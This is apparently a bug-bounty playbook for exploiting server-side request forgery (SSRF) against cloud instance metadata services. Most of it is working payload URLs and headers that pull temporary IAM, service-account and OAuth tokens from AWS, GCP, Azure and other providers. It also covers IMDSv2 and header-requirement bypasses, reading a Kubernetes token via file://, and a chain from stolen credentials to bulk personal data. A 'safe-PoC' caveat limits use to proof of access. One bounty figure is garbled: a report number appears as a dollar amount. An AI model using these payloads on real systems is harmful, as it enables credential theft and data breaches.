# Cloud Metadata Extraction (the SSRF payday)

The moment you confirm a server-side fetch on a cloud-hosted target, go for the instance metadata service
(IMDS). It hands out temporary IAM credentials → cloud API → S3/GCS/RDS → **mass PII** (the Golden Goose).

> **Safe-PoC mandate (claude.md):** capture the **IAM role name** and the **presence** of credential fields
> (`AccessKeyId`, `Token`, `expiration`). Do **NOT** use, replay, or exfiltrate live keys beyond proof.
> Redact secrets in the report. Never mutate cloud resources.

---

## AWS — IMDSv1 (no header; works with GET-only / renderer / redirect SSRF)

```
# 1. List roles attached to the instance:
http://169.254.169.254/latest/meta-data/iam/security-credentials/
   → returns e.g.  s3-readonly-role

# 2. Pull that role's temporary creds:
http://169.254.169.254/latest/meta-data/iam/security-credentials/s3-readonly-role
   → JSON: { "AccessKeyId":"ASIA...", "SecretAccessKey":"...", "Token":"...", "Expiration":"..." }

# 3. Identity / account context (great for the report, no secrets):
http://169.254.169.254/latest/dynamic/instance-identity/document   → accountId, region, instanceId, imageId
http://169.254.169.254/latest/meta-data/iam/info                    → InstanceProfileArn
http://169.254.169.254/latest/user-data/                            → bootstrap scripts (often secrets!)
http://169.254.169.254/latest/meta-data/                            → enumerate everything
```

**Proof-of-access (no exfil)** — show creds *work* without touching data:
```bash
# Using the captured temp creds (read-only identity call only):
aws sts get-caller-identity     # prints Arn/Account → proves the role; reads nothing sensitive
```

---

## AWS — IMDSv2 (token-required; needs a PUT)

IMDSv2 requires a session token obtained via **PUT**. Renderer/redirect SSRF usually can't PUT → IMDSv1
targets stay exploitable. Full-control SSRF (you set method + headers, e.g. via Burp-driven webhook) can:
```
# Step 1 — get token (TTL up to 6h):
PUT http://169.254.169.254/latest/api/token
Header: X-aws-ec2-metadata-token-ttl-seconds: 21600
   → returns the token string

# Step 2 — use token on every metadata GET:
GET http://169.254.169.254/latest/meta-data/iam/security-credentials/
Header: X-aws-ec2-metadata-token: <TOKEN>
```
Bypass angles when you can't set headers/method directly:
- **gopher://** to craft the raw PUT with the TTL header (see protocol-smuggling.md), capture token, then
  craft the authenticated GET — only viable if the SSRF echoes the response (full-read) and gopher is allowed.
- **307/308 redirect** preserves method+body → if you control a redirector you can turn a server's POST/PUT
  into the IMDSv2 token PUT.
- If hop-limit is default (1) and you're going through a proxy, the request may be dropped — note it.

---

## GCP (header `Metadata-Flavor: Google` required)

```
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
   Header: Metadata-Flavor: Google
   → { "access_token":"ya29...", "expires_in":3599, "token_type":"Bearer" }

http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email   Header: Metadata-Flavor: Google
http://metadata.google.internal/computeMetadata/v1/project/project-id                          Header: Metadata-Flavor: Google
http://metadata.google.internal/computeMetadata/v1/instance/attributes/                        Header: Metadata-Flavor: Google   # startup scripts, ssh-keys
```
Header-free bypasses (when SSRF can't set headers):
```
# Legacy v1beta1 endpoint historically needs NO Metadata-Flavor header:
http://metadata.google.internal/computeMetadata/v1beta1/instance/service-accounts/default/token?alt=json
http://metadata.google.internal/computeMetadata/v1beta1/instance/service-accounts/default/?recursive=true&alt=json
# Some configs honor this query alias:
...?alt=json
```
GCP token → `Authorization: Bearer ya29...` against `https://storage.googleapis.com/...` (list buckets) or
`https://secretmanager.googleapis.com/...`. (Vimeo $549882 leaked GCP SSH keys this way.)

---

## Azure IMDS (header `Metadata: true` required)

```
http://169.254.169.254/metadata/instance?api-version=2021-02-01
   Header: Metadata: true
   → subscriptionId, resourceGroup, vmId, etc.

http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
   Header: Metadata: true
   → { "access_token":"eyJ0...", "resource":"https://management.azure.com/", ... }
```
`resource=` can be swapped for `https://storage.azure.com/`, `https://vault.azure.net/`, `https://graph.microsoft.com/`.
Azure strictly requires the header AND rejects `X-Forwarded-For` present → needs full header control (gopher or
a fetcher that lets you set arbitrary headers).

---

## Other providers (quick hits)

```
DigitalOcean:  http://169.254.169.254/metadata/v1/             (no header) → user-data, ssh keys, region
Alibaba Cloud: http://100.100.100.200/latest/meta-data/ram/security-credentials/   (no header)
Oracle OCI:    http://169.254.169.254/opc/v2/instance/         Header: Authorization: Bearer Oracle
               http://169.254.169.254/opc/v2/identity/cert.pem  (instance principal cert)
Hetzner:       http://169.254.169.254/hetzner/v1/metadata
Kubernetes:    http://169.254.169.254 (node IMDS) — also try the API server / kubelet on the pod network;
               read /var/run/secrets/kubernetes.io/serviceaccount/token via file:// for the SA token.
OpenStack:     http://169.254.169.254/openstack/latest/meta_data.json  + /user_data
```

---

## REQUIRED-HEADER MATRIX (decide reachability before you burn time)

| Cloud | Header needed | Reachable via GET-only / renderer SSRF? | Reachable via redirect SSRF? | Needs gopher/header-control? |
|-------|---------------|------------------------------------------|------------------------------|------------------------------|
| AWS IMDSv1 | none | ✅ | ✅ | no |
| AWS IMDSv2 | `X-aws-ec2-metadata-token` (+PUT) | ❌ | ⚠️ (307/308 PUT) | yes |
| GCP | `Metadata-Flavor: Google` | ❌ (except v1beta1 alias) | ❌ | yes (or v1beta1) |
| Azure | `Metadata: true` | ❌ | ❌ | yes |
| DigitalOcean | none | ✅ | ✅ | no |
| Alibaba | none | ✅ | ✅ | no |
| Oracle OCI | `Authorization: Bearer Oracle` | ❌ | ❌ | yes |

---

## CHAIN: metadata → cloud API → mass PII (Golden Goose)

```
SSRF → IMDS creds (role X) → sts get-caller-identity (prove, no data) →
  enumerate role policy → if s3:ListBucket/GetObject → list buckets → READ A BENIGN OBJECT KEY as proof
  → report: "role X grants S3 read across N buckets containing [PII type]"  (do NOT dump real PII)
```
Report the *capability* (role + policy + one benign listing), not a dump. That's a Critical without abusing data.

---

## REAL REPORTS to study

- Evernote (258↑, /reports/1189367): **full-read SSRF → AWS metadata + LFI**. The renderer/full-read sink.
- Dropbox/HelloSign ($4,913, /reports/923132): SSRF → **AWS private key** disclosure.
- Snapchat (417↑, /reports/530974): JS-based SSRF exfiltrating **Google metadata**.
- Vimeo (273↑, /reports/549882): SSRF leaking **GCP SSH keys** via upload.
- Slack (320↑, /reports/333419): TURN server proxying to **metadata** + internal.
